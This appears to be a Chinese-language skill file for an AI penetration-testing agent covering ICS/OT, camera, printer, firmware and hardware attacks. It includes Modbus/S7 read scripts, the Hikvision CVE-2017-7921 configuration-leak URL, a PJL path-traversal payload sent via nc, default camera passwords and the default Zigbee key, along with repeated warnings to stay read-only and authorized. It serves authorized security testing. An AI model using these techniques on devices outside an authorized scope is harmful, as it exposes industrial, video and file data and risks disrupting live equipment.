---
name: ics-ot-and-embedded-attacks
description: 工控与嵌入式——暴露 502/102/9100 等设备端口或拿到固件/硬件时用：Modbus/S7 只读取证、固件提取与仿真、摄像头打印机。
category: system
layer: technique
tags: [ics, ot, scada, modbus, s7, iot, firmware, hardware, printer, camera]
---

# 技能：工控、嵌入式与硬件面

> **加载判据**：本技能处理"非 Web 的物理/设备面"。
## 判据：什么时候这是设备面

- 端口：`502`(Modbus)、`102`(S7)、`44818`(EtherNet/IP)、`20000`(DNP3)、`9100/631/515`(打印)、`554`(RTSP)、`161`(SNMP)、`47808`(BACnet)
- 指纹：管理页出现 `Siemens`、`Schneider`、`WAGO`、`Moxa`、`Hikvision`、`Dahua`、`HP LaserJet`、`CUPS`
- 资产属性里 `tech` 命中摄像头/打印机/PLC/路由器 → 直接进对应小节

## 一、Modbus（502，最常见）

```bash
# 发现：标准 Modbus 读设备标识（功能码 43/14）
nmap -p502 --script modbus-discover <ip>
# 读（安全，只读）
mbpoll -m tcp -a 1 -t 4 -r 0 -c 10 <ip>     # -t 4=输入寄存器 3=保持寄存器 0=线圈 1=离散输入
```

```python
# pymodbus：读保持寄存器 + 读线圈
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient("<ip>", port=502); c.connect()
print(c.read_holding_registers(0, count=10, slave=1))
print(c.read_coils(0, count=16, slave=1))
```

**判据**：能读出非零寄存器并稳定复现，就是"未授权可读工业数据"；从寄存器值里认出业务量（液位/温度/流量寄存器常是 ×10 的整数）才算把影响说清。**不要写**（功能码 5/6/15/16），除非授权明确要求验证可写性。

## 二、西门子 S7（102）

```bash
nmap -p102 --script s7-info <ip>   # 拿 ModuleTypeName / SerialNumber / ASName / 固件版本
```

```python
import snap7
c = snap7.client.Client(); c.connect("<ip>", 0, 1)   # rack 0, slot 1 最常见
print(c.get_cpu_info())      # 模块型号与版本
print(c.get_cpu_state())     # Run/Stop
print(c.db_read(1, 0, 100))  # 读 DB1 前 100 字节（需知道 DB 定义才能解释）
```

版本号 + 型号是**漏洞匹配的起点**（不是结论）：查该型号/固件是否落在已知 CVE 范围内，再谈利用；`get_cpu_state()=Run` 说明是生产在用设备，任何写操作风险极高。

## 三、固件（拿到 bin 之后）

```bash
binwalk -Me firmware.bin            # 提取（v3 或 unblob 更稳）
file firmware.bin; strings -n 8 firmware.bin | grep -iE 'pass|key|token|admin'
# 挂载常见根文件系统
sudo mount -o loop,ro squashfs-root.sqsh /mnt/fw
```

找这四类东西，命中即写 fact：
1. **硬编码凭据**：`/etc/shadow`、`/etc/passwd`、`nvram` 默认值、`config.json` 里的 admin 密码
2. **调试后门**：`telnetd`/`dropbear` 启动脚本、`/etc/init.d/` 里带 `-l /bin/sh` 的项
3. **更新机制**：固件包签名校验是否存在（无签名 = 可刷恶意固件）
4. **私钥/证书**：设备间通信与云平台接入用的固定 key

仿真（可选）：`qemu-mipsel -L ./rootfs ./bin/httpd` 起服务再打；跑不起来就转静态分析，不要卡在仿真上。

## 四、摄像头 / RTSP

```bash
# 常见路径（顺序试，别一次扫满）
ffprobe -v error -rtsp_transport tcp rtsp://<ip>:554/Streaming/Channels/101
curl -s "http://<ip>/ISAPI/Security/userCheck" | head        # 海康
curl -s "http://<ip>/cgi-bin/magicBox.cgi?action=getSystemInfo"   # 大华
```

- 默认口令：`admin/admin`、`admin/12345`、`admin/888888`、`root/root`（命中要登记为弱口令，不要只截个图）
- 海康配置泄露（CVE-2017-7921）：`/System/configurationFile?auth=YWRtaW46MTEK` 下载配置后解密取账号
- 判断"能看到画面"：`ffprobe` 拿到流信息即成立；录制一小段（`-t 3`）作为证据，别长时间拉流

## 五、打印机（9100/631/515）

```bash
# PJL 直发（PostScript/PJL 均走裸端口）
printf '\x1b%%-12345X@PJL INFO ID\n\x1b%%-12345X' | nc <ip> 9100
printf '\x1b%%-12345X@PJL FSUPLOAD NAME="0:\\..\\..\\..\\windows\\win.ini"\n' | nc <ip> 9100
```

- `snmpwalk -v2c -c public <ip> 1.3.6.1.2.1.43`（打印设备 MIB）能读型号/耗材/队列
- Web 管理面默认口令、匿名 LDAP/FTP 打印目录
- **判据**：能读出设备文件系统内容或队列里的历史任务 → 信息泄露成立；改配置/刷固件属高危写操作，需明确授权

## 六、硬件面（Zigbee / RFID / CAN / UART）

只有拿到物理接入或抓到无线包时才进入，做到"能证明"就停：

| 面 | 取数方式 | 关键判据 |
|---|---|---|
| Zigbee | CC2531/nRF + Wireshark，channel 11–26 | 抓到明文即未加密；默认信任中心密钥 `5A:69:67:42:...`（"ZigBeeAlliance01"）可解全网 |
| RFID/NFC | Proxmark3 `hf search` → `hf mf autopwn` | Mifare Classic 默认密钥/弱密钥可读全扇区 → 可克隆 |
| CAN | SocketCAN：`ip link set can0 up type can bitrate 500000`，`candump can0` | 能读到周期性状态帧即总线可达；发帧（`cansend`）会直接动作车辆，必须授权 |
| UART | 找 GND/VCC/TX/RX → USB-TTL → 试 115200/57600/38400/9600 | 落到 U-Boot 或 login 提示符即物理面拿下 |
| JTAG | OpenOCD + 对应芯片 cfg | 能 halt CPU / dump flash |

## 记录与误判

- 每条设备结论都要带**设备标识**（型号/固件/序列号）+ **读数**（寄存器值、文件路径、流信息），只写"存在未授权访问"没有意义。
- 端口开着但协议不回（只 SYN-ACK）：判 `port_open_no_service`，不要判漏洞。
- 弱口令登录成功后立刻停止爆破，避免把设备锁死（工控设备常有失败锁定且无法远程解锁）。
- 生产环境（`get_cpu_state=Run`、流量持续）里**只读**；任何写操作先确认授权范围。

## 相关技能

- 通用服务未授权与弱口令：`../unauthorized-access-common-services/SKILL.md`
- 内网横向与跳板：`../tunneling-and-pivoting/SKILL.md`
- 流量取证（抓包分析设备协议）：`../traffic-analysis-pcap/SKILL.md`
